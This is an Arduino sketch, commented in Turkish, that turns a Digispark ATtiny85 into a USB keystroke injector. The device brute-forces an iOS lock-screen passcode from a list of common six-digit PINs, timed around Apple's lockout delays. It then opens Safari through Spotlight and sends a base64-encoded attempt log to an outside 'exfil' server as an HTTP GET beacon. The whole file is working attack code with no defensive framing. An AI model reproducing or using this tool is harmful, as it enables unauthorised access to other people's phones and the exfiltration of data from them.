/*
 * ============================================================
 *  ios_pin_bruteforce.ino
 *  Kart   : Digispark ATtiny85 (Default - 16.5 MHz) / Micronucleus
 *  Kütüphane : DigiKeyboard.h
 *  Hedef  : iOS kilit ekranı (Enter Passcode tuş takımı)
 *
 *  Akış:
 *    1) Listedeki PIN'leri sırayla yazar (iOS uzunluk dolunca
 *       passcode'u otomatik gönderir)
 *    2) Apple'ın kademeli kilitlenme süreleri kadar bekler
 *    3) Deneme log'unu ("a=<adet>;l=<sonPIN>") üretir
 *    4) Log'u URL-safe base64'e çevirir
 *    5) cmd+space -> "safari" -> cmd+L -> http://HOST/u/ID?d=<b64>
 *       (exfil: HTTP GET beacon)
 *
 *  NOT: Spotlight/Safari yalnızca telefon AÇIKKEN erişilebilir.
 *       10. denemede cihaz kilitlenirse beacon çalışmaz.
 * ============================================================
 */

#include <DigiKeyboard.h>
#include <avr/pgmspace.h>

/* ---------------- EXFIL SUNUCUSU ---------------- */
#define HOST "10.0.0.1:8080"   /* issuer IP:port */
#define ID   "ios01"           /* vaka kimliği */

/* ---------------- AYARLAR ---------------- */
#define STARTUP_WAIT_MS 3000UL /* bootloader + iOS HID tanıma */
#define KEY_DELAY_MS    130UL  /* hane arası */
#define URL_DELAY_MS    45UL   /* URL/Safari yazım hızı */
#define SUBMIT_DELAY_MS 700UL  /* son haneden sonra */
#define PRESS_ENTER     0      /* 1 = PIN'den sonra Return de gönder */
#define BEACON          1      /* 1 = sonuçta Safari ile beacon at */

/* ---------------- DENENECEK PIN'LER ----------------
   Hepsi cihazın passcode uzunluğunda olmalı (4 veya 6).   */
const char* pins[] = {
  "000000",
  "111111",
  "123456",
  "654321",
  "010203",
  "121212",
  "258000",
  "000123",
  "999999",
  "123123"
};

/* Apple Security Guide tablosu (her hatalı denemeden SONRA):
   1-3: yok | 4: 1 dk | 5: 5 dk | 6: 15 dk
   7: 1 saat | 8: 3 saat | 9: 8 saat | 10: cihaz kilitli   */
const uint32_t waitAfterAttempt[] = {
  3000UL, 3000UL, 4000UL, 60000UL, 300000UL,
  900000UL, 3600000UL, 10800000UL, 28800000UL
};

const uint8_t PIN_COUNT  = sizeof(pins) / sizeof(pins[0]);
const uint8_t WAIT_COUNT = sizeof(waitAfterAttempt) / sizeof(waitAfterAttempt[0]);

/* URL-safe base64 alfabesi (- ve _, padding yok) */
static const char B64[] PROGMEM =
  "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";

/* ---------------- YARDIMCILAR ---------------- */
static void typeStr(const char *s, unsigned long d) {
  while (*s) {
    DigiKeyboard.print(*s++);
    DigiKeyboard.delay(d);
  }
}

/* URL-safe, padding'siz base64 (küçük buffer'lar için) */
static void b64enc(char *out, const char *in, uint8_t n) {
  uint8_t i = 0, o = 0, rem;
  while (i + 3 <= n) {
    uint32_t v = ((uint32_t)(uint8_t)in[i] << 16) |
                 ((uint32_t)(uint8_t)in[i + 1] << 8) |
                 (uint8_t)in[i + 2];
    out[o++] = (char)pgm_read_byte(&B64[(v >> 18) & 63]);
    out[o++] = (char)pgm_read_byte(&B64[(v >> 12) & 63]);
    out[o++] = (char)pgm_read_byte(&B64[(v >> 6) & 63]);
    out[o++] = (char)pgm_read_byte(&B64[v & 63]);
    i += 3;
  }
  rem = n - i;
  if (rem == 1) {
    uint32_t v = (uint32_t)(uint8_t)in[i] << 16;
    out[o++] = (char)pgm_read_byte(&B64[(v >> 18) & 63]);
    out[o++] = (char)pgm_read_byte(&B64[(v >> 12) & 63]);
  } else if (rem == 2) {
    uint32_t v = ((uint32_t)(uint8_t)in[i] << 16) |
                 ((uint32_t)(uint8_t)in[i + 1] << 8);
    out[o++] = (char)pgm_read_byte(&B64[(v >> 18) & 63]);
    out[o++] = (char)pgm_read_byte(&B64[(v >> 12) & 63]);
    out[o++] = (char)pgm_read_byte(&B64[(v >> 6) & 63]);
  }
  out[o] = 0;
}

/* ---------------- EXFIL ---------------- */
static void exfil(void) {
  char log[16];
  char b64[28];
  uint8_t n = 0;
  const char *last = pins[PIN_COUNT - 1];

  /* log: a=<adet>;l=<sonPIN>  (sprintf kullanmıyoruz: flash tasarrufu) */
  log[n++] = 'a';
  log[n++] = '=';
  log[n++] = (char)('0' + (PIN_COUNT / 10) % 10);
  log[n++] = (char)('0' + PIN_COUNT % 10);
  log[n++] = ';';
  log[n++] = 'l';
  log[n++] = '=';
  while (*last && n < 14) {
    log[n++] = *last++;
  }

  b64enc(b64, log, n);

  /* Spotlight -> Safari */
  DigiKeyboard.sendKeyStroke(KEY_SPACE, MOD_GUI_LEFT);
  DigiKeyboard.delay(1500);
  typeStr("safari", URL_DELAY_MS);
  DigiKeyboard.delay(1500);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(5000);

  /* Adres çubuğu + beacon */
  DigiKeyboard.sendKeyStroke('l', MOD_GUI_LEFT);
  DigiKeyboard.delay(1000);
  typeStr("http://" HOST "/u/" ID "?d=", URL_DELAY_MS);
  typeStr(b64, URL_DELAY_MS);
  DigiKeyboard.delay(300);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(1500);
}

/* ---------------- ANA AKIŞ ---------------- */
void setup() {
  DigiKeyboard.sendKeyStroke(0);
  DigiKeyboard.delay(STARTUP_WAIT_MS);
}

void loop() {
  static uint8_t i = 0;
  static uint8_t state = 0;   /* 0: deneme, 1: exfil, 2: bitti */

  if (state == 2) {
    DigiKeyboard.delay(1000);
    return;
  }

  if (state == 0) {
    typeStr(pins[i], KEY_DELAY_MS);
    DigiKeyboard.delay(SUBMIT_DELAY_MS);

#if PRESS_ENTER
    DigiKeyboard.sendKeyStroke(KEY_ENTER);
    DigiKeyboard.delay(300);
#endif

    DigiKeyboard.delay(waitAfterAttempt[i < WAIT_COUNT ? i : WAIT_COUNT - 1]);

    i++;
    if (i >= PIN_COUNT) {
      state = BEACON ? 1 : 2;
    }
    return;
  }

  exfil();
  state = 2;
}
